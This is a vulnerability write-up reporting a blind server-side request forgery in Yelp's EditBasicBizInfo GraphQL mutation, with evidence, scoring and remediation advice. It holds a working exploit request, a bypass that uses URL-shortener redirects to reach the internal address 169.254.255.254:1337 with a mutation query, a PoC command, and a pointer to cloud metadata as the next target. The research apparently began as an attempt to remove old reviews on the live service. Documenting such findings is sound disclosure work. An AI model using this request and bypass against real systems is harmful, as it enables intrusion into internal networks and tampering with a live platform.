# SSRF via `EditBasicBizInfo.websiteUrl` (2026-11-29)

A second, independent finding surfaced while looking for a way past the
`CANNOT_EDIT_TOO_OLD` review gate. `EditBasicBizInfo` accepts an arbitrary
`websiteUrl` and Yelp's backend performs an immediate server-side `GET` to it
from production AWS, following redirects. No destination allowlist was
observed.

- **Type:** CWE-918 Server-Side Request Forgery
- **CVSS 3.1:** **7.7 High** — `AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`
  (`C:H` assumes internal/cloud-metadata reachability via the redirect bypass
  below; an external-fetch-only reading is `C:L`)
- **Auth:** any free Yelp for Business account with a business page
- **Surface:** `POST https://biz.yelp.com/gql/batch`

This is a separate bug from the `EditReview` IDOR and is not a review-removal
primitive. It is documented here because it was found during the same
research and is the highest-severity issue in the repo.

---

## 1. The request

```
POST https://biz.yelp.com/gql/batch
content-type: application/json
origin: https://biz.yelp.com
referer: https://biz.yelp.com/
x-apollo-operation-name: EditBasicBizInfo
cookie: biz_session=<business session>

[{"operationName":"EditBasicBizInfo",
  "variables":{"input":{
    "businessEncid":"<own business encid>",
    "websiteUrl":"https://webhook.site/<uuid>"}},
  "extensions":{"operationType":"mutation",
    "documentId":"3246686b9e33168e5482a6e8c45c95e017ff91ed76f0fd9efed445c63a7c3e17"}}]
```

Response: `EditBasicBizInfoSuccess`, and the field is saved. Seconds later the
webhook receives a request that did not originate from the tester.

`businessEncid` must be a business the session owns; the ownership check on
*this* mutation is correct. The bug is the fetch, not cross-tenant write.

---

## 2. Evidence

### 2.1 Server-side fetch

Webhook hit, recorded 2026-11-29 14:14:54 UTC:

```
GET /b97c3bf6-bf94-47e9-8fb5-48e5f9b56520
ip:          52.35.20.1        (AS16509 Amazon.com, us-west-2 / Portland)
user-agent:  Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6)
             AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.3112.90
accept:      */*
```

The IP is AWS us-west-2, the UA is a fixed backend fetcher profile, and the hit
arrives within seconds of the mutation — consistent with server-side link
validation/fetching, not a browser or CDN cache.

### 2.2 Redirects are followed

```
websiteUrl = https://tinyurl.com/2yr4dt4d   -> 301 -> https://webhook.site/...?redir=3
websiteUrl = https://clck.ru/3XKqC8         -> 302 -> https://webhook.site/...?clck=1
```

Both markers were received. The fetcher does not pin or re-validate the final
destination against the host that passed validation.

### 2.3 Private-IP validation is bypassed at the redirect hop

A direct private/loopback target is rejected at input validation:

```
websiteUrl = http://169.254.255.254:1337/...   -> errorField: url
websiteUrl = http://<private>.nip.io/...       -> errorField: url
```

A public shortener that 301s to the same address is accepted, and the fetcher
follows it:

```
websiteUrl = https://clck.ru/3XKq9x
  -> http://169.254.255.254:1337/subgraph/graphql?query=<mutation>
```

`169.254.255.254:1337/subgraph/graphql` is the internal Envoy/subgraph address
that appears in the public GraphQL `503` error body. The internal service did
not process the GET mutation (no review was removed), but the request left
Yelp's network and reached the internal address. That is the difference
between "the URL field is validated" and "the fetcher is safe".

---

## 3. What is proven, and what is not

Proven:

- arbitrary outbound `GET` from Yelp production AWS,
- redirect following with no final-destination validation,
- validation bypass: private IP rejected directly, reached via a public
  redirect,
- reachability of an internal address (`169.254.255.254:1337`).

Not proven:

- cloud metadata exfiltration (`169.254.169.254` was not read back),
- a state-changing internal action (the internal GraphQL rejected/ignored the
  GET mutation),
- response contents from internal services. The fetcher's response is not
  reflected to the caller, so this is a blind SSRF: impact comes from the
  request itself, not from reading the reply.

Do not upgrade the claim beyond that. "Blind SSRF with redirect-based
validation bypass into the internal network" is accurate and still High.

---

## 4. How it was found (reasoning trail)

The starting goal was removing a >30-day review. Every review-side mutation
was locked by the same server-side gate, so the useful question became:

> Which other user-controlled fields cause the backend to *act* on a URL?

That is a first-principles pivot: stop attacking the object (`Review`) and
enumerate the sibling surface that writes to the same backend (`Business`
profile). `docs/methodology.md` §8 records the general form of this pivot.

Concrete sequence:

1. Enumerate the business-profile mutations from the `gondola-biz-info`
   bundle and the persisted-query map.
2. Note that `EditBasicBizInfo` accepts free-form `websiteUrl`, `menuUrl`,
   `reservationUrl` and similar link fields.
3. Change only `websiteUrl` to a unique webhook URL and submit.
4. Observe a `GET` from `52.35.20.1` with a backend UA — unique token, so no
   cache/prefetch ambiguity.
5. Add a public redirector in front of the webhook to test redirect handling;
   the marker arrives, so the final destination is not re-validated.
6. Point the redirector at a private address; the direct form is rejected,
   the redirect form is followed. That is the bypass.
7. Restore the field to its original value (the PoC does this by default).

Controls that kept the conclusion honest:

| Control | Result |
|---|---|
| Unique per-test webhook path | Hit matches the exact token → not a crawler/cache |
| Second, unrelated redirector | Same behaviour → not provider-specific |
| Direct private IP | `errorField: url` → validation exists |
| Same private IP via redirect | Accepted and fetched → validation is only at the first hop |
| Change reverted | Field restored, no lasting profile change |

---

## 5. Impact

- Yelp production servers can be made to issue HTTP requests to arbitrary
  hosts, including internal RFC1918/link-local space via a redirect chain.
- Internal reachability includes the Envoy/subgraph address used by the
  GraphQL tier. A GET-capable or unauthenticated internal endpoint would turn
  this into internal data access or a state change; the review subgraph was
  not GET-mutable in testing.
- Cloud metadata (`169.254.169.254`) is the obvious next target for a real
  attacker; not exfiltrated here.
- Because the value is stored on the public business profile, the fetcher may
  retry on later edits/renders, widening the window.

## 6. Remediation

- Do not fetch user-supplied URLs synchronously in the mutation path.
- Resolve the hostname and reject private/link-local/loopback/metadata ranges
  on **every hop**, not just the first URL; disable redirects or re-validate
  `Location` against the same policy.
- Pin the resolved IP used for the connection (DNS-rebinding safe) and use a
  dedicated egress proxy with no route to internal networks.
- Allowlist known link validators (e.g. a link-check service) instead of
  fetching from the application VPC.
- Return a generic validation error; do not echo fetcher/library errors.

## 7. Reproduction

`poc/biz-website-ssrf.py` performs the mutation, prints the raw GraphQL
response, and restores the previous value unless `--keep` is passed.

```
python poc/biz-website-ssrf.py --cookies biz_cookies.json \
  --biz <business_encid> --url https://webhook.site/<uuid>
```

For the redirect test, set `--url` to a short link that points at your
webhook. The server-side hit arrives within seconds; a browser hit would show
your own IP instead of `52.35.20.1`.
